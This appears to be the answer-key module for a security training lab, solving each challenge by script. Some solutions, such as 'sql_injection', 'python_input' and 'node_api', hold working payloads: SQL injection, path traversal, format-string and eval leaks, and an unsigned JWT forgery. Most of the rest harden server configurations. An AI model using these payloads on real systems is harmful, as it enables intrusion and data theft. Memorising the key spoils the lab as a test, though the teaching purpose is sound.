"""Solutions for every challenge, using only what a player has.

Each function returns text that contains the flags, by objective. Objectives without a
flag are left out: the function brings the lab into the state that they ask for.
"""

import base64
import html
import json
import time
from collections.abc import Callable
from urllib.parse import quote, urlencode

from client import Lab

Solution = Callable[[Lab], dict[str, str]]


def welcome(lab: Lab) -> dict[str, str]:
    _, headers, page = lab.request("/")
    hidden = lab.request("/robots.txt")[2].split("Disallow: ")[1].strip()
    return {
        "page-source": page,
        "response-header": headers["x-welcome"],
        "hidden-page": lab.request(hidden)[2],
    }


def linux_filesystem(lab: Lab) -> dict[str, str]:
    flags = {
        "hidden-file": lab.run("cat $(find /srv/reports -name '.*' -type f)"),
        "file-owner": lab.run("cat $(find /srv/shared -user marta)"),
        "locked-file": lab.run("chmod u+r letters/locked.txt && cat letters/locked.txt"),
        "closed-directory": lab.run(
            "cat $(grep -o '/srv/vault/[a-z0-9.-]*txt' /srv/reports/*.txt)"
        ),
    }
    lab.run("chmod 600 letters/locked.txt")  # The bonus objective.
    return flags


def http_basics(lab: Lab) -> dict[str, str]:
    status, headers, _ = lab.request("/news")
    assert status == 302 and headers["location"] == "/news/latest.html"
    status, door, _ = lab.request("/door")
    assert status == 405
    assert lab.request("/lounge")[0] == 403
    assert "HACKIN{" not in lab.request("/members", headers={"Cookie": "membership=guest"})[2]
    return {
        "redirect": headers["x-editor-note"],
        "method": lab.request("/door", door["allow"])[2],
        "referer": lab.request("/lounge", headers={"Referer": "http://partner.example/"})[2],
        "cookie": lab.request("/members", headers={"Cookie": "membership=gold"})[2],
    }


def sql_injection(lab: Lab) -> dict[str, str]:
    def sign_in(name: str) -> str:
        form = {"Content-Type": "application/x-www-form-urlencoded"}
        body = urlencode({"name": name, "password": "x"})
        return lab.request("/login.php", "POST", form, body)[2]

    def search(text: str) -> str:
        return lab.request(f"/?search={quote(text)}")[2]

    assert "Wrong name or password" in sign_in("admin")
    assert "Teapot" in search("tea") and "HACKIN{" not in search("")
    assert "Database error" in search("'")
    tables = search("' UNION SELECT table_name, 1 FROM information_schema.tables -- ")
    assert "staff_notes" in tables
    # The shop's account cannot read files.
    assert "root:" not in search("' UNION SELECT LOAD_FILE('/etc/passwd'), 1 -- ")
    return {
        "login-bypass": sign_in("admin' -- "),
        "hidden-product": search("' OR 1=1 -- "),
        "other-table": search("' UNION SELECT note, 1 FROM staff_notes -- "),
    }


def python_input(lab: Lab) -> dict[str, str]:
    def ask(path: str, value: str) -> str:
        return html.unescape(lab.request(f"{path}={quote(value)}")[2])

    assert "/app/private/backup.txt" in ask("/notes?name", "todo.txt")
    assert "HACKIN{" not in ask("/notes?name", "../private/backup.txt")
    # The other flags must not be readable with the notes reader.
    assert "only .txt" in ask("/notes?name", "....//settings.json")
    assert "42" in ask("/calculator?expression", "6 * 7")
    leak = "{user.__init__.__globals__[SETTINGS][SIGNING_KEY]}"
    return {
        "path-traversal": ask("/notes?name", "....//private/backup.txt"),
        "format-string": ask("/greeting?template", leak),
        "code-execution": ask("/calculator?expression", "open('/app/vault/flag').read()"),
    }


def node_api(lab: Lab) -> dict[str, str]:
    def call(method: str, path: str, token: str = "", body: object = None) -> tuple[int, str]:
        headers = {"Authorization": f"Bearer {token}", "Content-Type": "application/json"}
        data = json.dumps(body) if body is not None else None
        status, _, text = lab.request(f"/api{path}", method, headers, data)
        return status, text

    def encode(value: object) -> str:
        return base64.urlsafe_b64encode(json.dumps(value).encode()).decode().rstrip("=")

    login = call("POST", "/login", body={"name": "player", "password": "parcel-party"})[1]
    token = json.loads(login)["token"]
    header, _, signature = token.split(".")
    assert call("GET", "/me")[0] == 401
    assert call("GET", "/me", f"{header}.{encode({'sub': 7})}.{signature}")[0] == 401
    assert call("GET", "/admin/report", token)[0] == 403
    [own_order] = json.loads(call("GET", "/orders", token)[1])

    call("PATCH", "/me", token, {"role": "admin"})
    forged = f"{encode({'alg': 'none'})}.{encode({'sub': own_order['handledBy']})}."
    return {
        "object-access": call("GET", f"/orders/{own_order['id'] - 2}", token)[1],
        "mass-assignment": call("GET", "/admin/report", token)[1],
        "forged-token": call("GET", "/inbox", forged)[1],
    }


def is_met(lab: Lab, objective: str) -> bool:
    """Run a lab's own check directly, which does not count as an attempt."""
    return "status=0" in lab.run(f"check {objective}; echo status=$?")


def linux_permissions(lab: Lab) -> dict[str, str]:
    # Locking everything is not a solution.
    lab.run("chmod -R 700 server")
    assert not is_met(lab, "public-files")
    lab.run("chmod 000 server/keys/web.key")
    assert not is_met(lab, "private-keys")

    lab.run("chmod 755 server; chmod -R o-w server; chmod 700 server/keys server/scripts/backup.sh")
    lab.run("chmod 600 server/keys/*; find server/public -type f -exec chmod 644 {} +")
    lab.run("find server/public -type d -exec chmod 755 {} +")
    return {}


def nginx_private_files(lab: Lab) -> dict[str, str]:
    lab.run("cp nginx.conf saved; sed -i 's/autoindex on;/deny all;/' nginx.conf; apply")
    assert not is_met(lab, "hidden-files"), "the shop has to keep working"
    assert "Applied" not in lab.run("echo broken >> nginx.conf; apply")

    rules = r"location ~ /\. { deny all; } location ~ \.(bak|sql)$ { deny all; }"
    lab.run(f"cp saved nginx.conf; echo '{rules}' > rules")
    lab.run("sed -i -e 's/autoindex on;/autoindex off; server_tokens off;/' nginx.conf")
    lab.run("sed -i '/autoindex off/r rules' nginx.conf")
    apply(lab)
    return {}


def apache_tidy_server(lab: Lab) -> dict[str, str]:
    lab.run("cp httpd.conf saved; sed -i 's/all granted/all denied/' httpd.conf; apply")
    assert not is_met(lab, "server-status"), "the website has to keep working"

    lab.run("cp saved httpd.conf; sed -i 's/Options Indexes/Options/' httpd.conf")
    lab.run("sed -i 's/Tokens Full/Tokens Prod/; s/Signature On/Signature Off/' httpd.conf")
    lab.run("sed -i 's/TraceEnable On/TraceEnable Off/' httpd.conf")
    lab.run("sed -i '/SetHandler/,/Location/s/granted/denied/' httpd.conf")
    apply(lab)
    return {}


def php_production_settings(lab: Lab) -> dict[str, str]:
    lab.run("sed -i 's/display_errors = On/display_errors = Off/' php.ini; apply")
    assert is_met(lab, "hide-errors") and not is_met(lab, "log-errors")

    lab.run(
        "sed -i 's/log_errors = Off/log_errors = On/; s/expose_php = On/expose_php = Off/' php.ini"
    )
    lab.run("sed -i 's|^;error_log =|error_log = /home/player/logs/php.log|' php.ini")
    lab.run("sed -i 's/httponly = 0/httponly = 1/; s/samesite =/samesite = Lax/' php.ini")
    apply(lab)
    return {}


def postgresql_roles(lab: Lab) -> dict[str, str]:
    def sql(statement: str, role: str = "postgres") -> str:
        return lab.run(f'psql -U {role} -c "{statement}"')

    sql("ALTER ROLE website NOSUPERUSER NOCREATEDB NOCREATEROLE")
    for role in ("website", "reports"):
        sql(f"REVOKE ALL ON ALL TABLES IN SCHEMA public FROM {role}")
    assert not is_met(lab, "website-rights"), "the website still needs some rights"
    assert not is_met(lab, "reports-read-only")

    sql("GRANT SELECT ON products TO website")
    sql("GRANT SELECT, INSERT ON orders TO website")
    sql("GRANT SELECT ON ALL TABLES IN SCHEMA public TO reports")
    sql("ALTER ROLE intern NOLOGIN")
    # The rights have the effect that the checks conclude from the catalog.
    order = "INSERT INTO orders (product_id, quantity) VALUES (1, 1)"
    assert "INSERT 0 1" in sql(order, "website")
    assert "permission denied" in sql("SELECT * FROM customers", "website")
    assert "permission denied" in sql(order, "reports")
    assert "not permitted to log in" in sql("SELECT 1", "intern")
    return {}


def nodejs_input_validation(lab: Lab) -> dict[str, str]:
    original = lab.run("cat app/validate.mjs")
    assert "return null;" in original

    def validate_with(body: str) -> None:
        code = (
            'import { products } from "./products.mjs";\n'
            f"export function validateOrder({{ product, quantity, address }}) {{\n{body}\n}}\n"
        )
        # Encoded, so that the shell leaves the code alone.
        lab.run(f"echo {base64.b64encode(code.encode()).decode()} | base64 -d > app/validate.mjs")

    def try_order(product: str) -> str:
        order = json.dumps({"product": product, "quantity": 1, "address": "x"})
        time.sleep(1.5)  # The running service restarts after a change.
        return lab.run(f"try-order '{order}'")

    validate_with('return "no";')
    assert "400" in try_order("teapot")
    assert not is_met(lab, "product"), "valid orders have to be accepted"
    # A plain lookup also finds inherited properties.
    validate_with('return products[product] ? null : "no";')
    assert "201" in try_order("teapot") and "400" in try_order("sofa")
    assert not is_met(lab, "product")

    validate_with("""
      if (!Number.isInteger(quantity) || quantity < 1 || quantity > 100) return "no";
      if (typeof product !== "string" || !Object.hasOwn(products, product)) return "no";
      if (typeof address !== "string" || !address.trim() || address.length > 200) return "no";
      return null;
    """)
    lab.run("sed -i 's/, details: error.stack//' app/server.mjs")
    return {}


def apply(lab: Lab) -> None:
    """Apply a changed configuration, and check that it outlives the terminal."""
    assert "Applied" in lab.run("apply")
    time.sleep(2)  # By then, everything that the terminal started has been ended.


def write_file(lab: Lab, path: str, text: str) -> None:
    """Replace a file. Encoded, so that the shell leaves the content alone."""
    data = base64.b64encode(text.encode()).decode()
    for start in range(0, len(data), 1500):
        redirect = ">" if start == 0 else ">>"
        lab.run(f"echo {data[start : start + 1500]} {redirect} /tmp/upload")
    lab.run(f"base64 -d /tmp/upload > {path}")


def linux_account_audit(lab: Lab) -> dict[str, str]:
    # Removing accounts and jobs altogether is not a solution.
    lab.run("cp -r audit saved; sed -i /support/d audit/etc/passwd; rm audit/etc/cron.d/*")
    assert not is_met(lab, "second-root") and not is_met(lab, "scheduled-jobs")
    lab.run("rm -r audit; mv saved audit; cd audit/etc; sed -i '/tmp/d; /report/d' cron.d/*")
    lab.run("cd audit/etc; sed -i 's/^support:x:0:/support:x:1003:/' passwd")
    nologin = "s#^(postgres|legacy)(:.*):[^:]*$#\\1\\2:/usr/sbin/nologin#"
    lab.run(f"cd audit/etc; sed -Ei '{nologin}' passwd; sed -i 's/^guest::/guest:!:/' shadow")
    # A rule without the arguments would allow every use of systemctl.
    lab.run("cd audit/etc; sed -i '/^ben /d; /^deploy/s#ALL$#/usr/bin/systemctl#' sudoers")
    assert not is_met(lab, "sudo-rules")
    lab.run("cd audit/etc; sed -i '/^deploy/s#$# restart shop#' sudoers")
    return {}


def nginx_headers_and_limits(lab: Lab) -> dict[str, str]:
    config = lab.run("cat nginx.conf")
    config = config[config.index("worker_processes") : config.rindex("}") + 1].replace("\r", "")

    def use(headers: str, zone_key: str, repeat_headers: bool) -> None:
        text = config.replace(
            "http {", f"http {{ limit_req_zone {zone_key} zone=a:1m rate=10r/m;", 1
        )
        login = (
            f"{headers} location = /login {{ limit_req zone=a burst=5 nodelay;"
            " limit_req_status 429; proxy_pass http://127.0.0.1:8081; }"
        )
        text = text.replace("client_max_body_size 0;", f"client_max_body_size 1m; {login}")
        if repeat_headers:
            text = text.replace("root /srv/site;", f"root /srv/site; {headers}")
        write_file(lab, "nginx.conf", text)
        apply(lab)

    names = ("X-Content-Type-Options nosniff", "X-Frame-Options DENY")
    policy = "Content-Security-Policy \"default-src 'self'\""
    simple = " ".join(f"add_header {header};" for header in (*names, policy))
    complete = simple.replace(";", " always;")
    # Headers that are missing from error pages, and one limit for all clients together.
    use(simple, "$server_port", repeat_headers=True)
    assert is_met(lab, "security-headers") and not is_met(lab, "headers-everywhere")
    lab.run("curl -s -o /dev/null 'http://127.0.0.1:8080/login?[1-30]'")
    assert not is_met(lab, "login-limit")
    # Headers that the location for static files does not inherit.
    use(complete, "$binary_remote_addr", repeat_headers=False)
    assert not is_met(lab, "headers-everywhere")

    use(complete, "$binary_remote_addr", repeat_headers=True)
    assert is_met(lab, "login-limit") and is_met(lab, "login-limit"), "the check can be repeated"
    return {}


def apache_access_rules(lab: Lab) -> dict[str, str]:
    lab.run("cp httpd.conf saved")

    def use(manager: str, method: str) -> None:
        rules = f"""
            <Location "/admin/">
                AuthType Basic
                AuthName "Manager"
                AuthUserFile /srv/auth/users
                Require {manager}
            </Location>
            <Location "/reports/">
                Require ip 127.0.5.0/24
            </Location>
            <Location "/api/">
                Require {method}
            </Location>
        """
        write_file(lab, "rules", rules)
        lab.run("cat saved rules > httpd.conf")
        lab.run("sed -i 's/AllowOverride All/AllowOverride None/' httpd.conf")
        apply(lab)

    use("valid-user", "all denied")
    assert not is_met(lab, "manager-area"), "the account visitor must stay outside"
    assert not is_met(lab, "read-only-interface"), "reading has to keep working"
    use("user manager", "method GET")
    return {}


def php_prepared_statements(lab: Lab) -> dict[str, str]:
    def page(name: str, body: str) -> None:
        write_file(lab, f"app/{name}.php", f'<?php\nrequire "db.php";\n{body}\n')

    # Removing apostrophes damages honest input.
    lab.run('sed -i \'s/?? "";/?? ""; $text = str_replace(chr(39), "", $text);/\' app/search.php')
    assert not is_met(lab, "search")
    # The name of a column cannot be a placeholder: this sorts by a constant.
    listing = """
        $sort = $_GET["sort"] ?? "title";
        %s
        echo "<h1>All books</h1>\\n<ul>\\n";
        foreach ($statement as $book) {
            echo "<li>" . htmlspecialchars($book["title"]) . ": " . $book["price"] . "</li>\\n";
        }
        echo "</ul>\\n";
    """
    query = "SELECT title, price FROM books ORDER BY"
    page("list", listing % f'$statement = $db->prepare("{query} ?"); $statement->execute([$sort]);')
    assert not is_met(lab, "sorting")

    allowed = 'if (!in_array($sort, ["title", "author", "price"], true)) $sort = "title";'
    page("list", listing % f'{allowed} $statement = $db->query("{query} $sort");')
    page(
        "search",
        """
        $statement = $db->prepare("SELECT title FROM books WHERE title LIKE ? ORDER BY title");
        $statement->execute(["%" . ($_GET["text"] ?? "") . "%"]);
        echo "<h1>Search</h1>\\n<ul>\\n";
        foreach ($statement as $book) {
            echo "<li>" . htmlspecialchars($book["title"]) . "</li>\\n";
        }
        echo "</ul>\\n";
        """,
    )
    page(
        "login",
        """
        $sql = "SELECT name FROM customers WHERE name = ? AND password = ?";
        $statement = $db->prepare($sql);
        $statement->execute([$_POST["name"] ?? "", $_POST["password"] ?? ""]);
        $customer = $statement->fetch();
        echo $customer ? "Welcome, " . htmlspecialchars($customer["name"]) : "Wrong name or password";
        """,
    )
    page(
        "book",
        """
        $statement = $db->prepare("SELECT title, author, price FROM books WHERE id = ?");
        $statement->execute([$_GET["id"] ?? ""]);
        $book = $statement->fetch();
        if (!$book) { http_response_code(404); exit("Not found"); }
        echo "<h1>" . htmlspecialchars($book["title"]) . "</h1>";
        """,
    )
    return {}


def postgresql_connection_rules(lab: Lab) -> dict[str, str]:
    # New rules at the end have no effect, because the first match counts.
    lab.run("echo 'host all postgres 127.0.0.1/32 reject' >> pg_hba.conf; apply")
    assert not is_met(lab, "local-administrator")
    assert "Not applied" in lab.run("cp pg_hba.conf saved; echo nonsense >> pg_hba.conf; apply")
    lab.run("cp saved pg_hba.conf; apply")

    # Without the setting, the server would store MD5 again.
    lab.run("""psql -U postgres -c "ALTER ROLE website PASSWORD 'silver-spoon'" """)
    assert not is_met(lab, "modern-passwords")
    for role, password in (("website", "silver-spoon"), ("reports", "paper-crane")):
        change = f"ALTER ROLE {role} PASSWORD '{password}'"
        lab.run(
            f"""psql -U postgres -c "SET password_encryption = 'scram-sha-256'" -c "{change}" """
        )

    rules = "local all postgres trust\nlocal {0} website,reports scram-sha-256\n"
    rules += "host {0} website,reports 127.0.0.1/32 scram-sha-256\n"
    write_file(lab, "pg_hba.conf", rules.format("all"))
    apply(lab)
    assert is_met(lab, "passwords-required") and not is_met(lab, "one-database")
    write_file(lab, "pg_hba.conf", rules.format("shop"))
    apply(lab)
    return {}


def nodejs_authorization(lab: Lab) -> dict[str, str]:
    routes = lab.run("cat app/routes.mjs").replace("\r", "")
    routes = routes[routes.index("import {") : routes.rindex("}") + 1] + "\n"
    found = 'if (!document) sendError(404, "Not found");'
    may_read = "(document.owner === user.id || document.sharedWith.includes(user.id))"
    read = f'if (!document || !{may_read}) sendError(404, "Not found");'

    # Whoever may read must not be able to write for that reason.
    write_file(lab, "app/routes.mjs", routes.replace(found, read))
    assert is_met(lab, "read-access") and not is_met(lab, "write-access")

    before, after = routes.split("export function changeDocument")
    owner = f'{read} if (document.owner !== user.id) sendError(403, "Owner only");'
    routes = (
        before.replace(found, read) + "export function changeDocument" + after.replace(found, owner)
    )
    routes = routes.replace(
        "return Object.assign(user, changes);",
        'if (typeof changes.displayName === "string") user.displayName = changes.displayName;'
        " return user;",
    )
    routes = routes.replace(
        "return Object.values(users);",
        'if (user.role !== "admin") sendError(403, "Administrators only");'
        " return Object.values(users);",
    )
    write_file(lab, "app/routes.mjs", routes)
    time.sleep(1.5)  # The running service restarts after a change.
    assert "404" in lab.run("ask cleo GET /documents/1")
    return {}


SOLUTIONS: dict[str, Solution] = {
    "beginner-welcome-001": welcome,
    "beginner-linux-filesystem-001": linux_filesystem,
    "beginner-http-basics-001": http_basics,
    "beginner-sql-injection-001": sql_injection,
    "beginner-linux-permissions-001": linux_permissions,
    "beginner-nginx-private-files-001": nginx_private_files,
    "beginner-apache-tidy-server-001": apache_tidy_server,
    "beginner-php-production-settings-001": php_production_settings,
    "beginner-postgresql-roles-001": postgresql_roles,
    "beginner-nodejs-input-validation-001": nodejs_input_validation,
    "intermediate-linux-account-audit-001": linux_account_audit,
    "intermediate-nginx-headers-and-limits-001": nginx_headers_and_limits,
    "intermediate-apache-access-rules-001": apache_access_rules,
    "intermediate-php-prepared-statements-001": php_prepared_statements,
    "intermediate-postgresql-connection-rules-001": postgresql_connection_rules,
    "intermediate-nodejs-authorization-001": nodejs_authorization,
    "intermediate-python-input-001": python_input,
    "intermediate-node-api-001": node_api,
}
